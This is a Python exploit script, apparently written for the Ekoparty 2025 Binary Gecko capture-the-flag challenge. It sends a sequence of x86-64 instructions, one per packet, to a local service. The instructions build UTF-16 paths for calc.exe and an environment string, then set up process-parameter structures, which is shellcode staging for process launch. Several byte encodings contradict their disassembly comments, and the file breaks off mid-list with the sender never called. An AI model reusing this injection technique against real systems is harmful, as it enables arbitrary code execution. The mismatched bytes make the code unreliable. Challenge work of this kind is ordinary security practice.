import socket, struct, time

HOST = "127.0.0.1"
PORT = 20259
COOKIE = b"Ekoparty 2025 - Binary Gecko challenge\x00"

def send_seq_same_socket(payloads, timeout=5):
    s = socket.socket()
    s.settimeout(timeout)
    s.connect((HOST, PORT))
    s.sendall(COOKIE)
    # consume greeting(s)
    try: s.recv(4096)
    except: pass
    try: s.recv(4096)
    except: pass

    for payload in payloads:
        s.sendall(struct.pack('<I', len(payload)))
        s.sendall(payload)
        # read server response (best-effort)
        try:
            resp = s.recv(4096)
            print("<<<", resp.decode(errors='replace'))
        except Exception as e:
            print("recv err", e)
        time.sleep(0.05)
    s.close()

# seq from your disassembly — each entry = one instruction (bytes)
# seq from your disassembly — each entry = one instruction (bytes)
seq = [
    #b'\x48\x83\xec\x08',                                 # 0x000: sub    rsp,0x8
    b'\x48\x81\xec\x40\x11\x00\x00',                     # 0x004: sub    rsp,0x1140
    b'\x48\x8d\x9c\x24\x40\x07\x00\x00\x00',                 # 0x00b: lea    rbx,[rsp+0x740]
    b'\xc6\x03\x5c',                                     # 0x013: mov    BYTE PTR [rbx],0x5c
    b'\xc6\x43\x01\x00',                                 # 0x016: mov    BYTE PTR [rbx+0x1],0x0
    b'\xc6\x43\x02\x3f',                                 # 0x01a: mov    BYTE PTR [rbx+0x2],0x3f
    b'\xc6\x43\x03\x00',                                 # 0x01e: mov    BYTE PTR [rbx+0x3],0x0
    b'\xc6\x43\x04\x3f',                                 # 0x022: mov    BYTE PTR [rbx+0x4],0x3f
    b'\xc6\x43\x05\x00',                                 # 0x026: mov    BYTE PTR [rbx+0x5],0x0
    b'\xc6\x43\x06\x5c',                                 # 0x02a: mov    BYTE PTR [rbx+0x6],0x5c
    b'\xc6\x43\x07\x00',                                 # 0x02e: mov    BYTE PTR [rbx+0x7],0x0
    b'\xc6\x43\x08\x43',                                 # 0x032: mov    BYTE PTR [rbx+0x8],0x43
    b'\xc6\x43\x09\x00',                                 # 0x036: mov    BYTE PTR [rbx+0x9],0x0
    b'\xc6\x43\x0a\x3a',                                 # 0x03a: mov    BYTE PTR [rbx+0xa],0x3a
    b'\xc6\x43\x0b\x00',                                 # 0x03e: mov    BYTE PTR [rbx+0xb],0x0
    b'\xc6\x43\x0c\x5c',                                 # 0x042: mov    BYTE PTR [rbx+0xc],0x5c
    b'\xc6\x43\x0d\x00',                                 # 0x046: mov    BYTE PTR [rbx+0xd],0x0
    b'\xc6\x43\x0e\x57',                                 # 0x04a: mov    BYTE PTR [rbx+0xe],0x57
    b'\xc6\x43\x0f\x00',                                 # 0x04e: mov    BYTE PTR [rbx+0xf],0x0
    b'\xc6\x43\x10\x69',                                 # 0x052: mov    BYTE PTR [rbx+0x10],0x69
    b'\xc6\x43\x11\x00',                                 # 0x056: mov    BYTE PTR [rbx+0x11],0x0
    b'\xc6\x43\x12\x6e',                                 # 0x05a: mov    BYTE PTR [rbx+0x12],0x6e
    b'\xc6\x43\x13\x00',                                 # 0x05e: mov    BYTE PTR [rbx+0x13],0x0
    b'\xc6\x43\x14\x64',                                 # 0x062: mov    BYTE PTR [rbx+0x14],0x64
    b'\xc6\x43\x15\x00',                                 # 0x066: mov    BYTE PTR [rbx+0x15],0x0
    b'\xc6\x43\x16\x6f',                                 # 0x06a: mov    BYTE PTR [rbx+0x16],0x6f
    b'\xc6\x43\x17\x00',                                 # 0x06e: mov    BYTE PTR [rbx+0x17],0x0
    b'\xc6\x43\x18\x77',                                 # 0x072: mov    BYTE PTR [rbx+0x18],0x77
    b'\xc6\x43\x19\x00',                                 # 0x076: mov    BYTE PTR [rbx+0x19],0x0
    b'\xc6\x43\x1a\x73',                                 # 0x07a: mov    BYTE PTR [rbx+0x1a],0x73
    b'\xc6\x43\x1b\x00',                                 # 0x07e: mov    BYTE PTR [rbx+0x1b],0x0
    b'\xc6\x43\x1c\x5c',                                 # 0x082: mov    BYTE PTR [rbx+0x1c],0x5c
    b'\xc6\x43\x1d\x00',                                 # 0x086: mov    BYTE PTR [rbx+0x1d],0x0
    b'\xc6\x43\x1e\x53',                                 # 0x08a: mov    BYTE PTR [rbx+0x1e],0x53
    b'\xc6\x43\x1f\x00',                                 # 0x08e: mov    BYTE PTR [rbx+0x1f],0x0
    b'\xc6\x43\x20\x79',                                 # 0x092: mov    BYTE PTR [rbx+0x20],0x79
    b'\xc6\x43\x21\x00',                                 # 0x096: mov    BYTE PTR [rbx+0x21],0x0
    b'\xc6\x43\x22\x73',                                 # 0x09a: mov    BYTE PTR [rbx+0x22],0x73
    b'\xc6\x43\x23\x00',                                 # 0x09e: mov    BYTE PTR [rbx+0x23],0x0
    b'\xc6\x43\x24\x74',                                 # 0x0a2: mov    BYTE PTR [rbx+0x24],0x74
    b'\xc6\x43\x25\x00',                                 # 0x0a6: mov    BYTE PTR [rbx+0x25],0x0
    b'\xc6\x43\x26\x65',                                 # 0x0aa: mov    BYTE PTR [rbx+0x26],0x65
    b'\xc6\x43\x27\x00',                                 # 0x0ae: mov    BYTE PTR [rbx+0x27],0x0
    b'\xc6\x43\x28\x6d',                                 # 0x0b2: mov    BYTE PTR [rbx+0x28],0x6d
    b'\xc6\x43\x29\x00',                                 # 0x0b6: mov    BYTE PTR [rbx+0x29],0x0
    b'\xc6\x43\x2a\x33',                                 # 0x0ba: mov    BYTE PTR [rbx+0x2a],0x33
    b'\xc6\x43\x2b\x00',                                 # 0x0be: mov    BYTE PTR [rbx+0x2b],0x0
    b'\xc6\x43\x2c\x32',                                 # 0x0c2: mov    BYTE PTR [rbx+0x2c],0x32
    b'\xc6\x43\x2d\x00',                                 # 0x0c6: mov    BYTE PTR [rbx+0x2d],0x0
    b'\xc6\x43\x2e\x5c',                                 # 0x0ca: mov    BYTE PTR [rbx+0x2e],0x5c
    b'\xc6\x43\x2f\x00',                                 # 0x0ce: mov    BYTE PTR [rbx+0x2f],0x0
    b'\xc6\x43\x30\x63',                                 # 0x0d2: mov    BYTE PTR [rbx+0x30],0x63
    b'\xc6\x43\x31\x00',                                 # 0x0d6: mov    BYTE PTR [rbx+0x31],0x0
    b'\xc6\x43\x32\x61',                                 # 0x0da: mov    BYTE PTR [rbx+0x32],0x61
    b'\xc6\x43\x33\x00',                                 # 0x0de: mov    BYTE PTR [rbx+0x33],0x0
    b'\xc6\x43\x34\x6c',                                 # 0x0e2: mov    BYTE PTR [rbx+0x34],0x6c
    b'\xc6\x43\x35\x00',                                 # 0x0e6: mov    BYTE PTR [rbx+0x35],0x0
    b'\xc6\x43\x36\x63',                                 # 0x0ea: mov    BYTE PTR [rbx+0x36],0x63
    b'\xc6\x43\x37\x00',                                 # 0x0ee: mov    BYTE PTR [rbx+0x37],0x0
    b'\xc6\x43\x38\x2e',                                 # 0x0f2: mov    BYTE PTR [rbx+0x38],0x2e
    b'\xc6\x43\x39\x00',                                 # 0x0f6: mov    BYTE PTR [rbx+0x39],0x0
    b'\xc6\x43\x3a\x65',                                 # 0x0fa: mov    BYTE PTR [rbx+0x3a],0x65
    b'\xc6\x43\x3b\x00',                                 # 0x0fe: mov    BYTE PTR [rbx+0x3b],0x0
    b'\xc6\x43\x3c\x78',                                 # 0x102: mov    BYTE PTR [rbx+0x3c],0x78
    b'\xc6\x43\x3d\x00',                                 # 0x106: mov    BYTE PTR [rbx+0x3d],0x0
    b'\xc6\x43\x3e\x65',                                 # 0x10a: mov    BYTE PTR [rbx+0x3e],0x65
    b'\xc6\x43\x3f\x00',                                 # 0x10e: mov    BYTE PTR [rbx+0x3f],0x0
    b'\xc6\x43\x40\x00',                                 # 0x112: mov    BYTE PTR [rbx+0x40],0x0
    b'\xc6\x43\x41\x00',                                 # 0x116: mov    BYTE PTR [rbx+0x41],0x0
    b'\x48\x8d\x9c\x24\x40\x03\x00\x00',                 # 0x11a: lea    rbx,[rsp+0x340]
    b'\x48\x8d\x84\x24\x48\x07\x00\x00',                 # 0x122: lea    rax,[rsp+0x748]
    b'\x48\x89\x03',                                     # 0x12a: mov    QWORD PTR [rbx],rax
    b'\x66\xc7\x84\x24\x60\x0f\x00\x00\x38\x00',         # 0x12d: mov    WORD PTR [rsp+0xf60],0x38
    b'\x66\xc7\x84\x24\x62\x0f\x00\x00\x3a\x00',         # 0x137: mov    WORD PTR [rsp+0xf62],0x3a
    b'\x48\x8d\x84\x24\x40\x03\x00\x00',                 # 0x141: lea    rax,[rsp+0x340]
    b'\x48\x89\x84\x24\x68\x0f\x00\x00',                 # 0x149: mov    QWORD PTR [rsp+0xf68],rax
    b'\x66\xc7\x84\x24\xc0\x0f\x00\x00\x40\x00',         # 0x151: mov    WORD PTR [rsp+0xfc0],0x40
    b'\x66\xc7\x84\x24\xc2\x0f\x00\x00\x42\x00',         # 0x15b: mov    WORD PTR [rsp+0xfc2],0x42
    b'\x48\x8d\x84\x24\x40\x07\x00\x00',                 # 0x165: lea    rax,[rsp+0x740]
    b'\x48\x89\x84\x24\xc8\x0f\x00\x00',                 # 0x16d: mov    QWORD PTR [rsp+0xfc8],rax
    b'\x66\xc7\x43\x32\x00\x00',                         # 0x175: mov    WORD PTR [rbx+0x32],0x0
    b'\x66\xc7\x43\x34\x02\x00',                         # 0x17b: mov    WORD PTR [rbx+0x34],0x2
    b'\x48\xc7\x43\x3a\x00\x00\x00\x00',                 # 0x181: mov    QWORD PTR [rbx+0x3a],0x0
    b'\x48\x8d\x9c\x24\x00\xe8\xff\xff',                 # 0x189: lea    rbx,[rsp-0x2000]
    b'\xc6\x03\x53',                                     # 0x191: mov    BYTE PTR [rbx],0x53
    b'\xc6\x43\x01\x00',                                 # 0x194: mov    BYTE PTR [rbx+0x1],0x0 
    b'\xc6\x43\x02\x79',                                 # 0x198: mov    BYTE PTR [rbx+0x2],0x79
    b'\xc6\x43\x03\x00',                                 # 0x19c: mov    BYTE PTR [rbx+0x3],0x0
    b'\xc6\x43\x04\x73',                                 # 0x1a0: mov    BYTE PTR [rbx+0x4],0x73
    b'\xc6\x43\x05\x00',                                 # 0x1a4: mov    BYTE PTR [rbx+0x5],0x0
    b'\xc6\x43\x06\x74',                                 # 0x1a8: mov    BYTE PTR [rbx+0x6],0x74
    b'\xc6\x43\x07\x00',                                 # 0x1ac: mov    BYTE PTR [rbx+0x7],0x0
    b'\xc6\x43\x08\x65',                                 # 0x1b0: mov    BYTE PTR [rbx+0x8],0x65
    b'\xc6\x43\x09\x00',                                 # 0x1b4: mov    BYTE PTR [rbx+0x9],0x0
    b'\xc6\x43\x0a\x6d',                                 # 0x1b8: mov    BYTE PTR [rbx+0xa],0x6d
    b'\xc6\x43\x0b\x00',                                 # 0x1bc: mov    BYTE PTR [rbx+0xb],0x0
    b'\xc6\x43\x0c\x52',                                 # 0x1c0: mov    BYTE PTR [rbx+0xc],0x52
    b'\xc6\x43\x0d\x00',                                 # 0x1c4: mov    BYTE PTR [rbx+0xd],0x0
    b'\xc6\x43\x0e\x6f',                                 # 0x1c8: mov    BYTE PTR [rbx+0xe],0x6f
    b'\xc6\x43\x0f\x00',                                 # 0x1cc: mov    BYTE PTR [rbx+0xf],0x0
    b'\xc6\x43\x10\x6f',                                 # 0x1d0: mov    BYTE PTR [rbx+0x10],0x6f
    b'\xc6\x43\x11\x00',                                 # 0x1d4: mov    BYTE PTR [rbx+0x11],0x0
    b'\xc6\x43\x12\x74',                                 # 0x1d8: mov    BYTE PTR [rbx+0x12],0x74
    b'\xc6\x43\x13\x00',                                 # 0x1dc: mov    BYTE PTR [rbx+0x13],0x0
    b'\xc6\x43\x14\x3d',                                 # 0x1e0: mov    BYTE PTR [rbx+0x14],0x3d
    b'\xc6\x43\x15\x00',                                 # 0x1e4: mov    BYTE PTR [rbx+0x15],0x0
    b'\xc6\x43\x16\x43',                                 # 0x1e8: mov    BYTE PTR [rbx+0x16],0x43
    b'\xc6\x43\x17\x00',                                 # 0x1ec: mov    BYTE PTR [rbx+0x17],0x0 
    b'\xc6\x43\x18\x3a',                                 # 0x1f0: mov    BYTE PTR [rbx+0x18],0x3a
    b'\xc6\x43\x19\x00',                                 # 0x1f4: mov    BYTE PTR [rbx+0x19],0x0
    b'\xc6\x43\x1a\x5c',                                 # 0x1f8: mov    BYTE PTR [rbx+0x1a],0x5c
    b'\xc6\x43\x1b\x00',                                 # 0x1fc: mov    BYTE PTR [rbx+0x1b],0x0
    b'\xc6\x43\x1c\x57',                                 # 0x200: mov    BYTE PTR [rbx+0x1c],0x57
    b'\xc6\x43\x1d\x00',                                 # 0x204: mov    BYTE PTR [rbx+0x1d],0x0
    b'\xc6\x43\x1e\x69',                                 # 0x208: mov    BYTE PTR [rbx+0x1e],0x69
    b'\xc6\x43\x1f\x00',                                 # 0x20c: mov    BYTE PTR [rbx+0x1f],0x0
    b'\xc6\x43\x20\x6e',                                 # 0x210: mov    BYTE PTR [rbx+0x20],0x6e
    b'\xc6\x43\x21\x00',                                 # 0x214: mov    BYTE PTR [rbx+0x21],0x0
    b'\xc6\x43\x22\x64',                                 # 0x218: mov    BYTE PTR [rbx+0x22],0x64
    b'\xc6\x43\x23\x00',                                 # 0x21c: mov    BYTE PTR [rbx+0x23],0x0
    b'\xc6\x43\x24\x6f',                                 # 0x220: mov    BYTE PTR [rbx+0x24],0x6f
    b'\xc6\x43\x25\x00',                                 # 0x224: mov    BYTE PTR [rbx+0x25],0x0
    b'\xc6\x43\x26\x77',                                 # 0x228: mov    BYTE PTR [rbx+0x26],0x77
    b'\xc6\x43\x27\x00',                                 # 0x22c: mov    BYTE PTR [rbx+0x27],0x0
    b'\xc6\x43\x28\x73',                                 # 0x230: mov    BYTE PTR [rbx+0x28],0x73
    b'\xc6\x43\x29\x00',                                 # 0x234: mov    BYTE PTR [rbx+0x29],0x0
    b'\xc6\x43\x2a\x00',                                 # 0x238: mov    BYTE PTR [rbx+0x2a],0x0
    b'\xc6\x43\x2b\x00',                                 # 0x23c: mov    BYTE PTR [rbx+0x2b],0x0
    b'\xc6\x43\x2c\x00',                                 # 0x240: mov    BYTE PTR [rbx+0x2c],0x0
    b'\xc6\x43\x2d\x00',                                 # 0x244: mov    BYTE PTR [rbx+0x2d],0x0
    b'\x48\x8d\x9c\x24\x40\x0b\x00\x00',                 # 0x248: lea    rbx,[rsp+0xb40]
    b'\xc6\x03\x43',                                     # 0x250: mov    BYTE PTR [rbx],0x43
    b'\xc6\x43\x01\x00',                                 # 0x253: mov    BYTE PTR [rbx+0x1],0x0
    b'\xc6\x43\x02\x3a',                                 # 0x257: mov    BYTE PTR [rbx+0x2],0x3a
    b'\xc6\x43\x03\x00',                                 # 0x25b: mov    BYTE PTR [rbx+0x3],0x0
    b'\xc6\x43\x04\x5c',                                 # 0x25f: mov    BYTE PTR [rbx+0x4],0x5c
    b'\xc6\x43\x05\x00',                                 # 0x263: mov    BYTE PTR [rbx+0x5],0x0
    b'\xc6\x43\x06\x00',                                 # 0x267: mov    BYTE PTR [rbx+0x6],0x0
    b'\xc6\x43\x07\x00',                                 # 0x26b: mov    BYTE PTR [rbx+0x7],0x0
    b'\x48\x81\xec\x00\x20\x00\x00',                     # 0x26f: sub    rsp,0x1000
    b'\x48\x8d\x1c\x24',                                 # 0x276: lea    rbx,[rsp]
    b'\x48\x89\x9c\x24\x30\x31\x00\x00',                 # 0x27a: mov    QWORD PTR [rsp+0x2130],rbx
    b'\xc7\x03\xb0\x06\x00\x00',                         # 0x282: mov    DWORD PTR [rbx],0x6b0
    b'\xc7\x43\x04\xb0\x06\x00\x00',                     # 0x288: mov    DWORD PTR [rbx+0x4],0x6b0
    b'\x48\xc7\x43\x08\x01\x00\x00\x00',                 # 0x28f: mov    QWORD PTR [rbx+0x8],0x1
    b'\x48\xc7\x43\x10\x00\x00\x00\x00',                 # 0x297: mov    QWORD PTR [rbx+0x10],0x0
    b'\x48\xc7\x43\x18\x00\x00\x00\x00',                 # 0x29f: mov    QWORD PTR [rbx+0x18],0x0
    b'\x48\xc7\x43\x20\x00\x00\x00\x00',                 # 0x2a7: mov    QWORD PTR [rbx+0x20],0x0
    b'\x48\xc7\x43\x28\x00\x00\x00\x00',                 # 0x2af: mov    QWORD PTR [rbx+0x28],0x0
    b'\x48\xc7\x43\x30\x00\x00\x00\x00',                 # 0x2b7: mov    QWORD PTR [rbx+0x30],0x0
    b'\x48\xc7\x43\x38\x00\x00\x00\x00',                 # 0x2bf: mov    QWORD PTR [rbx+0x38],0x0
    b'\x48\x8d\x84\x24\x40\x2b\x00\x00',                 # 0x2c7: lea    rax,[rsp+0x1b40]
    b'\x48\x89\x43\x40',                                 # 0x2cf: mov    QWORD PTR [rbx+0x40],rax
    b'\x48\xc7\x43\x48\x00\x00\x00\x00',                 # 0x2d3: mov    QWORD PTR [rbx+0x48],0x0
    b'\x48\xc7\x43\x50\x00\x00\x00\x00',                 # 0x2db: mov    QWORD PTR [rbx+0x50],0x0
    b'\x48\xc7\x43\x58\x00\x00\x00\x00',                 # 0x2e3: mov    QWORD PTR [rbx+0x58],0x0
    b'\x48\xc7\x43\x60\x38\x00\x3a\x00',                 # 0x2eb: mov    QWORD PTR [rbx+0x60],0x3a0038
    b'\x48\x8d\x84\x24\x40\x23\x00\x00',                 # 0x2f3: lea    rax,[rsp+0x1340]
    b'\x48\x89\x84\x24\x00\x20\x00\x00',                 # 0x2fb: mov    QWORD PTR [rsp+0x1000],rax
    b'\x48\x89\x84\x24\x08\x20\x00\x00',                 # 0x303: mov    QWORD PTR [rsp+0x1008],rax
    b'\x48\x8d\x84\x24\x00\x20\x00\x00',                 # 0x30b: lea    rax,[rsp+0x1000]
    b'\x48\x89\x43\x68',                                 # 0x313: mov    QWORD PTR [rbx+0x68],rax
    b'\x48\xc7\x43\x70\x00\x00\x00\x00',                 # 0x317: mov    QWORD PTR [rbx+0x70],0x0
    b'\x48\x8d\x03',                                     # 0x31f: lea    rax,[rbx]
    b'\x48\x8d\x84\x24\x80\x20\x00\x00',                 # 0x322: lea    rax,[rsp+0x1080]
    b'\x48\x89\x84\x24\x80\x20\x00\x00',                 # 0x32a: mov    QWORD PTR [rsp+0x1080],rax
    b'\x48\x89\x84\x24\x88\x20\x00\x00',                 # 0x332: mov    QWORD PTR [rsp+0x1088],rax
    b'\x48\x8d\x84\x24\x80\x20\x00\x00',                 # 0x33a: lea    rax,[rsp+0x1080]
    b'\x48\x89\x43\x78',                                 # 0x342: mov    QWORD PTR [rbx+0x78],rax
    b'\x48\x8d\x84\x24\x00\x08\x00\x00',                 # 0x346: lea    rax,[rsp-0x1000]
    b'\x48\x89\x83\x80\x00\x00\x00',                     # 0x34e: mov    QWORD PTR [rbx+0x80],rax
    b'\x48\xc7\x83\x88\x00\x00\x00\x00\x00\x00\x00',     # 0x355: mov    QWORD PTR [rbx+0x88],0x0
    b'\x48\xc7\x83\x90\x00\x00\x00\x00\x00\x00\x00',     # 0x360: mov    QWORD PTR [rbx+0x90],0x0
    b'\x48\xc7\x83\x98\x00\x00\x00\x00\x00\x00\x00',     # 0x36b: mov    QWORD PTR [rbx+0x98],0x0
    b'\x48\xc7\x83\xa0\x00\x00\x00\x00\x00\x00\x00',     # 0x376: mov    QWORD PTR [rbx+0xa0],0x0
    b'\x48\xc7\x83\xa8\x00\x00\x00\x00\x00\x00\x00',     # 0x381: mov    QWORD PTR [rbx+0xa8],0x0
    b'\x48\xc7\x83\xb0\x00\x00\x00\x00\x00\x00\x00',     # 0x38c: mov    QWORD PTR [rbx+0xb0],0x0
    b'\x48\xc7\x83\xb8\x00\x00\x00\x00\x00\x00\x00',     # 0x397: mov    QWORD PTR [rbx+0xb8],0x0
    b'\x48\xc7\x83\xc0\x00\x00\x00\x00\x00\x00\x00',     # 0x3a2: mov    QWORD PTR [rbx+0xc0],0x0
    b'\x48\xc7\x83\xc8\x00\x00\x00\x00\x00\x00\x00',     # 0x3ad: mov    QWORD PTR [rbx+0xc8],0x0
    b'\x48\xc7\x83\xd0\x00\x00\x00\x00\x00\x00\x00',     # 0x3b8: mov    QWORD PTR [rbx+0xd0],0x0
    b'\x48\xc7\x83\xd8\x00\x00\x00\x00\x00\x00\x00',     # 0x3c3: mov    QWORD PTR [rbx+0xd8],0x0
    b'\x48\xc7\x83\xe0\x00\x00\x00\x00\x00\x00\x00',     # 0x3ce: mov    QWORD PTR [rbx+0xe0],0x0
    b'\x48\xc7\x83\xe8\x00\x00\x00\x00\x00\x00\x00',     # 0x3d9: mov    QWORD PTR [rbx+0xe8],0x0
    b'\x48\xc7\x83\xf0\x00\x00\x00\x00\x00\x00\x00',     # 0x3e4: mov    QWORD PTR [rbx+0xf0],0x0
    b'\x48\xc7\x83\xf8\x00\x00\x00\x00\x00\x00\x00',     # 0x3ef: mov    QWORD PTR [rbx+0xf8],0x0
    b'\x48\xc7\x83\x00\x01\x00\x00\x00\x00\x00\x00',     # 0x3fa: mov    QWORD PTR [rbx+0x100],0x0
    b'\x48\xc7\x83\x08\x01\x00\x00\x00\x00\x00\x00',     # 0x405: mov    QWORD PTR [rbx+0x108],0x0
    b'\x48\xc7\x83\x10\x01\x00\x00\x00\x00\x00\x00',     # 0x410: mov    QWORD PTR [rbx+0x110],0x0
    b'\x48\xc7\x83\x18\x01\x00\x00\x00\x00\x00\x00',     # 0x41b: mov    QWORD PTR [rbx+0x118],0x0
    b'\x48\xc7\x83\x20\x01\x00\x00\x00\x00\x00\x00',     # 0x426: mov    QWORD PTR [rbx+0x120],0x0
    b'\x48\xc7\x83\x28\x01\x00\x00\x00\x00\x00\x00',     # 0x431: mov    QWORD PTR [rbx+0x128],0x0
    b'\x48\xc7\x83\x30\x01\x00\x00\x00\x00\x00\x00',     # 0x43c: mov    QWORD PTR [rbx+0x130],0x0
    b'\x48\xc7\x83\x38\x01\x00\x00\x00\x00\x00\x00',     # 0x447: mov    QWORD PTR [rbx+0x138],0x0
    b'\x48\xc7\x83\x40\x01\x00\x00\x00\x00\x00\x00',     # 0x452: mov    QWORD PTR [rbx+0x140],0x0
    b'\x48\xc7\x83\x48\x01\x00\x00\x00\x00\x00\x00',     # 0x45d: mov    QWORD PTR [rbx+0x148],0x0
    b'\x48\xc7\x83\x50\x01\x00\x00\x00\x00\x00\x00',     # 0x468: mov    QWORD PTR [rbx+0x150],0x0
    b'\x48\xc7\x83\x58\x01\x00\x00\x00\x00\x00\x00',     # 0x473: mov    QWORD PTR [rbx+0x158],0x0
    b'\x48\xc7\x83\x60\x01\x00\x00\x00\x00\x00\x00',     # 0x47e: mov    QWORD PTR [rbx+0x160],0x0
    b'\x48\xc7\x83\x68\x01\x00\x00\x00\x00\x00\x00',     # 0x489: mov    QWORD PTR [rbx+0x168],0x0
    b'\x48\xc7\x83\x70\x01\x00\x00\x00\x00\x00\x00',     # 0x494: mov    QWORD PTR [rbx+0x170],0x0
    b'\x48\xc7\x83\x78\x01\x00\x00\x00\x00\x00\x00',     # 0x49f: mov    QWORD PTR [rbx+0x178],0x0
    b'\x48\xc7\x83\x80\x01\x00\x00\x00\x00\x00\x00',     # 0x4aa: mov    QWORD PTR [rbx+0x180],0x0
    b'\x48\xc7\x83\x88\x01\x00\x00\x00\x00\x00\x00',     # 0x4b5: mov    QWORD PTR [rbx+0x188],0x0
    b'\x48\xc7\x83\x90\x01\x00\x00\x00\x00\x00\x00',     # 0x4c0: mov    QWORD PTR [rbx+0x190],0x0
    b'\x48\xc7\x83\x98\x01\x00\x00\x00\x00\x00\x00',     # 0x4cb: mov    QWORD PTR [rbx+0x198],0x0
    b'\x48\xc7\x83\xa0\x01\x00\x00\x00\x00\x00\x00',     # 0x4d6: mov    QWORD PTR [rbx+0x1a0],0x0
    b'\x48\xc7\x83\xa8\x01\x00\x00\x00\x00\x00\x00',     # 0x4e1: mov    QWORD PTR [rbx+0x1a8],0x0
    b'\x48\xc7\x83\xb0\x01\x00\x00\x00\x00\x00\x00',     # 0x4ec: mov    QWORD PTR [rbx+0x1b0],0x0
    b'\x48\xc7\x83\xb8\x01\x00\x00\x00\x00\x00\x00',     # 0x4f7: mov    QWORD PTR [rbx+0x1b8],0x0
    b'\x48\xc7\x83\xc0\x01\x00\x00\x00\x00\x00\x00',     # 0x502: mov    QWORD PTR [rbx+0x1c0],0x0
    b'\x48\xc7\x83\xc8\x01\x00\x00\x00\x00\x00\x00',     # 0x50d: mov    QWORD PTR [rbx+0x1c8],0x0
    b'\x48\xc7\x83\xd0\x01\x00\x00\x00\x00\x00\x00',     # 0x518: mov    QWORD PTR [rbx+0x1d0],0x0
    b'\x48\xc7\x83\xd8\x01\x00\x00\x00\x00\x00\x00',     # 0x523: mov    QWORD PTR [rbx+0x1d8],0x0
    b'\x48\xc7\x83\xe0\x01\x00\x00\x00\x00\x00\x00',     # 0x52e: mov    QWORD PTR [rbx+0x1e0],0x0
    b'\x48\xc7\x83\xe8\x01\x00\x00\x00\x00\x00\x00',     # 0x539: mov    QWORD PTR [rbx+0x1e8],0x0
    b'\x48\xc7\x83\xf0\x01\x00\x00\x00\x00\x00\x00',     # 0x544: mov    QWORD PTR [rbx+0x1f0],0x0
    b'\x48\xc7\x83\xf8\x01\x00\x00\x00\x00\x00\x00',     # 0x54f: mov    QWORD PTR [rbx+0x1f8],0x0
    b'\x48\xc7\x83\x00\x02\x00\x00\x00\x00\x00\x00',     # 0x55a: mov    QWORD PTR [rbx+0x200],0x0
    b'\x48\xc7\x83\x08\x02\x00\x00\x00\x00\x00\x00',     # 0x565: mov    QWORD PTR [rbx+0x208],0x0
    b'\x48\xc7\x83\x10\x02\x00\x00\x00\x00\x00\x00',     # 0x570: mov    QWORD PTR [rbx+0x210],0x0
    b'\x48\xc7\x83\x18\x02\x00\x00\x00\x00\x00\x00',     # 0x57b: mov    QWORD PTR [rbx+0x218],0x0
    b'\x48\xc7\x83\x20\x02\x00\x00\x00\x00\x00\x00',     # 0x586: mov    QWORD PTR [rbx+0x220],0x0
    b'\x48\xc7\x83\x28\x02\x00\x00\x00\x00\x00\x00',     # 0x591: mov    QWORD PTR [rbx+0x228],0x0
    b'\x48\xc7\x83\x30\x02\x00\x00\x00\x00\x00\x00',     # 0x59c: mov    QWORD PTR [rbx+0x230],0x0
    b'\x48\xc7\x83\x38\x02\x00\x00\x00\x00\x00\x00',     # 0x5a7: mov    QWORD PTR [rbx+0x238],0x0
    b'\x48\xc7\x83\x40\x02\x00\x00\x00\x00\x00\x00',     # 0x5b2: mov    QWORD PTR [rbx+0x240],0x0
    b'\x48\xc7\x83\x48\x02\x00\x00\x00\x00\x00\x00',     # 0x5bd: mov    QWORD PTR [rbx+0x248],0x0
    b'\x48\xc7\x83\x50\x02\x00\x00\x00\x00\x00\x00',     # 0x5c8: mov    QWORD PTR [rbx+0x250],0x0
    b'\x48\xc7\x83\x58\x02\x00\x00\x00\x00\x00\x00',     # 0x5d3: mov    QWORD PTR [rbx+0x258],0x0
    b'\x48\xc7\x83\x60\x02\x00\x00\x00\x00\x00\x00',     # 0x5de: mov    QWORD PTR [rbx+0x260],0x0
    b'\x48\xc7\x83\x68\x02\x00\x00\x00\x00\x00\x00',     # 0x5e9: mov    QWORD PTR [rbx+0x268],0x0
    b'\x48\xc7\x83\x70\x02\x00\x00\x00\x00\x00\x00',     # 0x5f4: mov    QWORD PTR [rbx+0x270],0x0
    b'\x48\xc7\x83\x78\x02\x00\x00\x00\x00\x00\x00',     # 0x5ff: mov    QWORD PTR [rbx+0x278],0x0
    b'\x48\xc7\x83\x80\x02\x00\x00\x00\x00\x00\x00',     # 0x60a: mov    QWORD PTR [rbx+0x280],0x0
    b'\x48\xc7\x83\x88\x02\x00\x00\x00\x00\x00\x00',     # 0x615: mov    QWORD PTR [rbx+0x288],0x0
    b'\x48\xc7\x83\x90\x02\x00\x00\x00\x00\x00\x00',     # 0x620: mov    QWORD PTR [rbx+0x290],0x0
    b'\x48\xc7\x83\x98\x02\x00\x00\x00\x00\x00\x00',     # 0x62b: mov    QWORD PTR [rbx+0x298],0x0
    b'\x48\xc7\x83\xa0\x02\x00\x00\x00\x00\x00\x00',     # 0x636: mov    QWORD PTR [rbx+0x2a0],0x0
    b'\x48\xc7\x83\xa8\x02\x00\x00\x00\x00\x00\x00',     # 0x641: mov    QWORD PTR [rbx+0x2a8],0x0
    b'\x48\xc7\x83\xb0\x02\x00\x00\x00\x00\x00\x00',     # 0x64c: mov    QWORD PTR [rbx+0x2b0],0x0
    b'\x48\xc7\x83\xb8\x02\x00\x00\x00\x00\x00\x00',     # 0x657: mov    QWORD PTR [rbx+0x2b8],0x0
    b'\x48\xc7\x83\xc0\x02\x00\x00\x00\x00\x00\x00',     # 0x662: mov    QWORD PTR [rbx+0x2c0],0x0
    b'\x48\xc7\x83\xc8\x02\x00\x00\x00\x00\x00\x00',     # 0x66d: mov    QWORD PTR [rbx+0x2c8],0x0
    b'\x48\xc7\x83\xd0\x02\x00\x00\x00\x00\x00\x00',     # 0x678: mov    QWORD PTR [rbx+0x2d0],0x0
    b'\x48\xc7\x83\xd8\x02\x00\x00\x00\x00\x00\x00',     # 0x683: mov    QWORD PTR [rbx+0x2d8],0x0
    b'\x48\xc7\x83\xe0\x02\x00\x00\x00\x00\x00\x00',     # 0x68e: mov    QWORD PTR [rbx+0x2e0],0x0
    b'\x48\xc7\x83\xe8\x02\x00\x00\x00\x00\x00\x00',     # 0x699: mov    QWORD PTR [rbx+0x2e8],0x0
    b'\x48\xc7\x83\xf0\x02\x00\x00\x00\x00\x00\x00',     # 0x6a4: mov    QWORD PTR [rbx+0x2f0],0x0
    b'\x48\xc7\x83\xf8\x02\x00\x00\x00\x00\x00\x00',     # 0x6af: mov    QWORD PTR [rbx+0x2f8],0x0
    b'\x48\xc7\x83\x00\x03\x00\x00\x00\x00\x00\x00',     # 0x6ba: mov    QWORD PTR [rbx+0x300],0x0
